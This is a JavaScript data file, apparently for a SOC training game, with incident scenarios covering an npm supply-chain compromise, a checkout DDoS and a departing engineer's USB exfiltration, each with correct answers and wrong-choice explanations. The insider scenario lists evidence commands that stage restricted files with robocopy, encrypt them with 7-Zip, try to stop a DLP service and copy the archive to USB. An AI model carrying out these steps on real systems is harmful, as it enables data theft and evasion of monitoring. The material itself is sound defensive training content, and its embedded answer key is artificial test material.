          order: ['Revoke PAT/NPM secrets, yank v2.4.9, and isolate compromised build runner'],
          dx: ['Supply-chain compromise via leaked CI token & malicious postinstall script'],
          tx: ['Rotate exposed secrets, enforce PR/commit signing & move to short-lived OIDC creds']
        },
        curveball: {
          prompt: 'Downstream checkout service auto-pulled @corp/sdk@2.4.9 ten minutes before you yanked it!',
          action: 'Rotate checkout service secrets/tokens, rebuild from clean pinned v2.4.8 & inspect runtime logs',
          why: 'Any runner that installed the trojanized package may have leaked its own deployment credentials.',
          traps: [
            ['Leave checkout service running with same credentials', 'Those secrets were likely captured during npm install.'],
            ['Publish v2.4.10 with empty postinstall without rotating secrets', 'Fixes future installs but leaves already-stolen keys valid.'],
            ['Disable all package lockfiles globally', 'Makes dependency hijacking easier, not harder.']
          ]
        },
        comms: {
          arrival: 'DevSecOps alert! An old deploy token pushed a poisoned npm package with a postinstall script stealing AWS keys!',
          wait: 'Downstream build runners are pulling v2.4.9 right now—revoke those tokens and yank it!',
          resolved: 'Package yanked, runner wiped, and we’re moving the pipeline to short-lived OIDC tokens.'
        },
        ref: {
          label: 'MITRE T1195.002 · Compromise Software Supply Chain',
          standard: 'SLSA / OpenSSF CI/CD Hardening & Short-Lived OIDC Credentials',
          url: 'https://attack.mitre.org/techniques/T1195/002/'
        }
      },

      // ── ID 8: Volumetric SYN Flood & L7 API DDoS (High) ──
      {
        id: 8,
        code: 'ALT-409',
        cardImage: 'media/card-8.png',
        exhibitImage: 'exhibits/ex-8.png',
        audioFiles: { arrival: 'audio/soc8-0.mp3', wait: 'audio/soc8-1.mp3', resolved: 'audio/soc8-2.mp3' },
        title: 'EDGE-GW-01 · Checkout DDoS',
        source: 'api.corp.example/checkout',
        chief: '480k req/s · 94% error rate',
        domain: 'Availability & DDoS Defense',
        severity: 1,
        hx: 'Edge gateway alerts spiked to 480,000 req/s targeting POST /checkout from 14,000 botnet IPs across 38 countries, exhausting origin worker pools and pushing checkout latency from 140 ms to 18s (503 errors).',
        order: 'Enable upstream CDN/WAF DDoS scrubbing + JS/bot rate-limiting challenge on /checkout',
        result: 'Scrubbing absorbed 96% of spoofed/bot traffic at the edge; origin CPU fell from 99% to 34% and legitimate checkout latency recovered to 190 ms.',
        dx: 'Distributed Layer-4 SYN / Layer-7 HTTP API Denial of Service attack (T1498 / T1499)',
        tx: 'Tune per-endpoint token-bucket rate limits + autoscale stateless edge + confirm zero hidden intrusion distraction',
        why: 'Mitigate volumetric L4/L7 floods upstream via CDN/WAF scrubbing and lock origins behind the edge — while auditing auth logs for covert smokescreen intrusions during the alert.',
        route: ROUTES[1],
        telemetryInit: { risk: 78, eps: 950, hosts: 2, mbps: 490, conf: 90 },
        telemetryTarget: { risk: 14, eps: 120, hosts: 1, mbps: 65, conf: 96 },
        probes: {
          siem: 'Edge logs: 14,200 distinct bot IPs sending identical headless Chrome UA with zero session cookies to POST /checkout (94% HTTP 503).',
          netflow: 'Inbound 4.2 Gbps SYN + HTTP burst saturating LB-01. Zero internal lateral movement or database data exfiltration detected so far.',
          edr: 'Origin API containers healthy with no suspicious shell/process spawns — pure resource exhaustion.'
        },
        exhibit: {
          kind: 'pcap_flow',
          title: 'Edge Telemetry · api.corp.example/checkout',
          meta: '480k req/s | 14,200 src IPs | Origin CPU 99% -> HTTP 503',
          tag: 'DDoS ACTIVE',
          badge: 'Verify no hidden intrusion behind DDoS smokescreen before closing!',
          rows: [
            { src: '14k Botnet Pool', dst: 'edge-01:443/checkout', proto: 'HTTPS', vol: '480k req/s', flag: 'FLOOD' },
            { src: 'Spoofed RFC-Any', dst: 'edge-01:443', proto: 'TCP SYN', vol: '4.2 Gbps', flag: 'FLOOD' },
            { src: 'Legit Customers', dst: 'edge-01:443/checkout', proto: 'HTTPS', vol: '1.2k req/s', flag: 'ALLOW' },
            { src: 'Origin API Pool', dst: 'RDS Primary', proto: 'TCP 5432', vol: 'Pool Max', flag: 'ANOMALY' },
            { src: 'EDR Process Check', dst: 'API Nodes', proto: 'LOCAL', vol: '0 shells', flag: 'BENIGN' },
            { src: 'Cloudflare/WAF', dst: 'Mitigation', proto: 'STATUS', vol: 'OFFLINE', flag: 'ANOMALY' }
          ],
          clues: [
            { x: 12, y: 84, w: 576, h: 24, label: '480k req/s L7 botnet flood' },
            { x: 12, y: 234, w: 576, h: 24, label: 'Edge scrubbing disabled' }
          ]
        },
        traps: [
          [
            ['Power off the entire production checkout cluster', 'Taking checkout offline achieves the exact goal of the attacker (100% outage).'],
            ['Block individual source IPs manually one by one', '14,200 rotating botnet IPs overwhelm manual firewall editing immediately.'],
            ['Increase database disk size to absorb HTTP floods', 'Disk storage does not solve connection-pool and edge bandwidth exhaustion.'],
            ['Disable all rate limits so legitimate requests get through', 'Removing limits lets bot traffic fully crush origin workers.'],
            ['Geo-block every country outside one office ZIP code', 'Blocks valid paying global customers alongside attackers.'],
            ['Dismiss alert as a harmless marketing traffic spike', 'Zero session cookies + identical fake UA + 94% 503 errors indicate malicious flooding.']
          ],
          [
            ['Authorized internal Nessus vulnerability scan (ALT-405)', 'Nessus comes from one internal IP under ROE, not 14,200 external botnet IPs.'],
            ['Black Friday organic viral traffic surge', 'Organic users carry valid cookies/carts and load assets; bots hammer POST /checkout bare.'],
            ['Misconfigured mobile app retry loop only from iOS v1.0', 'Traffic uses headless spoofed desktop UAs across 38 countries with SYN flooding.'],
            ['Database schema migration locking one table', '4.2 Gbps inbound edge SYN flood proves external volumetric attack.'],
            ['DNS propagation delay after CDN swap', 'Does not generate 480k req/s flood traffic.'],
            ['TLS 1.3 downgrade compatibility issue', 'Unrelated to volumetric bandwidth saturation.']
          ],
          [
            ['Skip checking auth/admin logs for diversion attacks', 'Attackers frequently launch DDoS floods as a smokescreen while credential-stuffing or breaching elsewhere.'],
            ['Leave origin server IPs publicly reachable bypassing CDN', 'Direct-to-origin exposure lets attackers bypass edge scrubbing completely.'],
            ['Keep infinite connection timeouts on API gateways', 'Long timeouts worsen worker-pool starvation during slow/flood attacks.'],
            ['Turn off edge DDoS protection permanently after recovery', 'Leaves checkout exposed to repeat waves immediately.'],
            ['Give public anonymous callers full unthrottled POST access', 'Violates API resilience and OWASP API4 unrestricted resource consumption.'],
            ['Share internal origin IPs inside public DNS TXT records', 'Directly exposes backend infrastructure to volumetric attacks.']
          ]
        ],
        variants: [
          ['LB-EDGE-03 · API Flood', 'api.corp.example/login', '390k req/s · botnet flood', 'Global botnet flooding /login with 390k req/s and spoofed SYN packets, starving real customer logins with 503 timeouts.'],
          ['CDN-ALERT · Checkout Surge', 'edge-us-east · /api/pay', '4.2 Gbps L4/L7 saturation', 'Edge alert fired for sudden 4.2 Gbps flood hitting payment API from 14,000 rotating IPs with zero valid cookies.']
        ],
        aliases: {
          order: ['Activate upstream WAF/CDN DDoS scrubbing and rate-limit challenge on /checkout'],
          dx: ['Distributed L4/L7 Denial of Service saturating API gateway workers'],
          tx: ['Enforce strict origin-lock behind CDN, API rate limits & audit for smokescreen attacks']
        },
        curveball: {
          prompt: 'During the DDoS alert, SIEM spots a quiet burst of 120 admin login attempts against /vpn/admin!',
          action: 'Keep scrubbing active AND block/lock targeted admin accounts while checking VPN MFA logs',
          why: 'Classic DDoS smokescreen: attackers distract the SOC with noisy floods while quietly testing admin credentials.',
          traps: [
            ['Dismiss VPN attempts until the DDoS ends completely', 'Lets the real intrusion progress while defenders stare at traffic charts.'],
            ['Turn off VPN MFA so remote staff can reconnect faster', 'Massively lowers defense right as admin accounts are being targeted.'],
            ['Clear all auth logs to free SIEM buffer space', 'Erases evidence of the covert intrusion attempt.']
          ]
        },
        comms: {
          arrival: 'Checkout ops! We’re getting slammed by 480k requests a second—94% HTTP 503 errors!',
          wait: 'Origin CPU is pinned at 99%! Turn on edge DDoS scrubbing before checkout goes dark!',
          resolved: 'Edge scrubbing absorbed the flood and checkout latency is back under 200 ms!'
        },
        ref: {
          label: 'MITRE T1498 / T1499 · Network & Endpoint Denial of Service',
          standard: 'CISA DDoS Mitigation & OWASP API4 Rate Limiting',
          url: 'https://attack.mitre.org/techniques/T1498/'
        }
      },

      // ── ID 9: Departing Insider Bulk USB IP Exfiltration (High) ──
      {
        id: 9,
        code: 'ALT-410',
        cardImage: 'media/card-9.png',
        exhibitImage: 'exhibits/ex-9.png',
        audioFiles: { arrival: 'audio/soc9-0.mp3', wait: 'audio/soc9-1.mp3', resolved: 'audio/soc9-2.mp3' },
        title: 'RND-WS-019 · Insider USB Exfil',
        source: 'ENG\\d.morales · Notice Period',
        chief: '14.2 GB encrypted 7z -> USB drive',
        domain: 'Insider Threat & DLP',
        severity: 1,
        hx: 'DLP flagged a departing R&D engineer (2 weeks’ notice on file) compressing 14.2 GB of proprietary CAD schematics with 7-Zip AES password encryption, disabling DLP USB alert service, and writing the archive to an unregistered SanDisk USB drive at 21:40 local.',
        order: 'Lock AD/SSO account access + preserve endpoint forensic image & engage HR/Legal chain of custody',
        result: 'Access frozen immediately; EDR captured 7-Zip archive staging path, USB serial ID, and file access history across 4 restricted patent folders.',
        dx: 'Malicious insider intellectual property exfiltration to removable media (T1052.001)',
        tx: 'Revoke all VPN/Git/repo tokens + enforce USB device-control blocklist + hand forensic package to Legal/CISO',
        why: 'Departing employees copying encrypted patent archives to unregistered USB drives require silent account freeze, intact forensic chain of custody, Legal/HR escalation, and endpoint USB controls.',
        route: ROUTES[4],
        telemetryInit: { risk: 86, eps: 210, hosts: 1, mbps: 265, conf: 91 },
        telemetryTarget: { risk: 12, eps: 16, hosts: 1, mbps: 2, conf: 98 },
        probes: {
          siem: 'HR feed flag: d.morales resignation submitted 6 days ago. Accessed 4 restricted /IP-Patents/ shares (10× normal baseline) at 21:32 local.',
          netflow: 'Zero authorized cloud backup ticket; internal SMB read burst 14.2 GB -> local staging C:\\Temp\\archive_p.7z.',
          edr: '7z.exe -p**** -mhe=on wrote 14.2 GB to E:\\ (SanDisk Extreme USB, serial 4C530001). Attempted net stop DLPService (blocked by tamper protect).'
        },
        exhibit: {
          kind: 'edr_tree',
          title: 'DLP / EDR Forensic Chain · RND-WS-019',
          meta: 'User: d.morales (Resignation Pending) | Time: 21:40 Local | USB: Unregistered',
          tag: 'INSIDER RISK',
          badge: '14.2 GB password-encrypted CAD schematics copied to personal USB',
          rows: [
            { depth: 0, proc: 'explorer.exe', pid: 'PID 3104', cmd: 'User session d.morales (2-week notice active)' },
            { depth: 1, proc: 'robocopy.exe', pid: 'PID 4428', cmd: '\\\\RND-NAS\\IP-Patents\\* -> C:\\Temp\\stage (14.2 GB)', bad: true },
            { depth: 2, proc: '7z.exe', pid: 'PID 4810', cmd: 'a -t7z -mhe=on -p[REDACTED] archive_p.7z C:\\Temp\\stage', bad: true },
            { depth: 2, proc: 'net.exe', pid: 'PID 5012', cmd: 'stop DLPService (ACCESS DENIED - tamper protection)', bad: true },
            { depth: 3, proc: 'USBWrite -> E:\\', pid: 'SN:4C530001', cmd: 'SanDisk Extreme Pro (Unregistered personal media)', bad: true }
          ],
          clues: [
            { x: 48, y: 102, w: 532, h: 32, label: '14.2 GB IP copied after hours' },
            { x: 112, y: 222, w: 468, h: 32, label: 'Unregistered personal USB drive' }
          ]
        },
        traps: [
          [
            ['Confront the engineer over chat before preserving logs', 'Tipping off a suspect before freezing accounts/preserving images risks immediate data destruction or extra copies.'],
            ['Ignore alert because the employee still has valid AD access', 'Legitimate job access does not authorize copying 14.2 GB of patents to personal USB during resignation.'],
            ['Wipe and reimage RND-WS-019 immediately to clean C:\\Temp', 'Wiping destroys legal chain-of-custody evidence required by HR and Legal counsel.'],
            ['Ask the engineer for the 7-Zip password directly via email', 'Prematurely notifies the user and bypasses HR/Legal investigation protocols.'],
            ['Disable tamper protection on DLPService to see why net stop failed', 'Tamper protection is working as designed — never turn it off.'],
            ['Allow unregistered USB drives permanently for R&D convenience', 'Creates an unmonitored exfiltration highway for crown-jewel IP.']
          ],
          [
            ['Routine IT-approved encrypted offsite tape backup', 'Approved backups never run from personal departing-user desktops via 7-Zip to SanDisk USBs.'],
            ['Standard software build cache compilation', 'Build caches do not read restricted /IP-Patents/ folders or try to stop DLPService.'],
            ['Harmless personal photo backup on lunch break', '14.2 GB sourced from \\\\RND-NAS\\IP-Patents\\ at 21:40 is proprietary corporate IP.'],
            ['Remote ransomware encrypting local disk (ALT-401)', 'No ransom note, no vssadmin deletion, and deliberate encrypted archive export to USB.'],
            ['Automated Windows Update staging folder', 'Windows Update never invokes 7z.exe -mhe=on or targets E:\\ removable drives.'],
            ['External phishing attachment dropped via email', 'No email lure; activity is authenticated local insider behavior.']
          ],
          [
            ['Handle privately inside IT without notifying HR or Legal', 'Insider IP theft requires formal Legal, HR, and CISO chain-of-custody involvement.'],
            ['Delete DLP audit logs after the employee leaves Friday', 'Destroys potential litigation evidence and fails compliance retention rules.'],
            ['Leave personal Git/Cloud tokens active until last day', 'Departing high-risk users need immediate revocation of all remote and repo tokens.'],
            ['Skip deploying removable-media blocklists across R&D', 'Without USB device control, identical leaks will recur.'],
            ['Publish employee name and full forensic details company-wide', 'Violates HR confidentiality and creates legal defamation exposure.'],
            ['Mark closed as benign once the laptop is turned in', 'A copy of the 14.2 GB encrypted archive already moved to personal media.']
          ]
        ],
        variants: [
          ['ENG-LAP-88 · After-Hours Exfil', 'ENG\\t.nguyen · Departing', '11.8 GB encrypted ZIP -> USB', 'DLP alerted on a resigning hardware engineer pulling 11.8 GB from restricted CAD folders, attempting to pause DLP, and writing an encrypted zip to removable media.'],
          ['DEV-WS-31 · Restricted IP Copy', 'RND\\k.patel · Notice Active', 'Bulk patent archive to flash drive', 'After-hours copy of source repositories into an AES-encrypted 7z written to an unregistered USB drive with tamper-protection stop attempt.']
        ],
        aliases: {
          order: ['Freeze user accounts, preserve forensic evidence & initiate HR/Legal chain of custody'],
          dx: ['Insider intellectual property exfiltration via removable USB media (T1052.001)'],
          tx: ['Revoke all VPN/repo tokens + enforce USB device control + escalate forensics to Legal/CISO']
        },
        curveball: {
          prompt: 'Audit reveals the same user synced 4.1 GB of /IP-Patents/ to a personal Google Drive account last night!',
          action: 'Preserve CASB/proxy logs, add cloud-exfil evidence to Legal hold & block unsanctioned personal cloud uploads',
          why: 'Insider cases frequently combine USB and personal cloud channels — documenting both protects legal IP recovery.',
          traps: [
            ['Ignore cloud upload since the laptop USB copy is already documented', 'Under-scopes the IP loss and misses potential ongoing external sharing.'],
            ['Log into the employee personal Google Drive yourself', 'Unauthorized access to a personal account violates privacy laws and taints evidence.'],
            ['Delete CASB logs showing personal cloud uploads', 'Constitutes spoliation of legal evidence.']
          ]
        },
        comms: {
          arrival: 'DLP alert. A departing R&D engineer just copied 14.2 GB of encrypted patent schematics onto a personal USB drive.',
          wait: 'They just tried to stop the DLP service—freeze their accounts quietly before they wipe evidence!',
          resolved: 'Accounts locked, USB serial preserved, and legal chain of custody is sealed. Clean response.'
        },
        ref: {
          label: 'MITRE T1052.001 · Exfiltration Over Physical Medium',
          standard: 'CISA Insider Threat Mitigation & Forensic Chain of Custody',
          url: 'https://attack.mitre.org/techniques/T1052/001/'
        }
      }
    ]
  }

  return pack
})
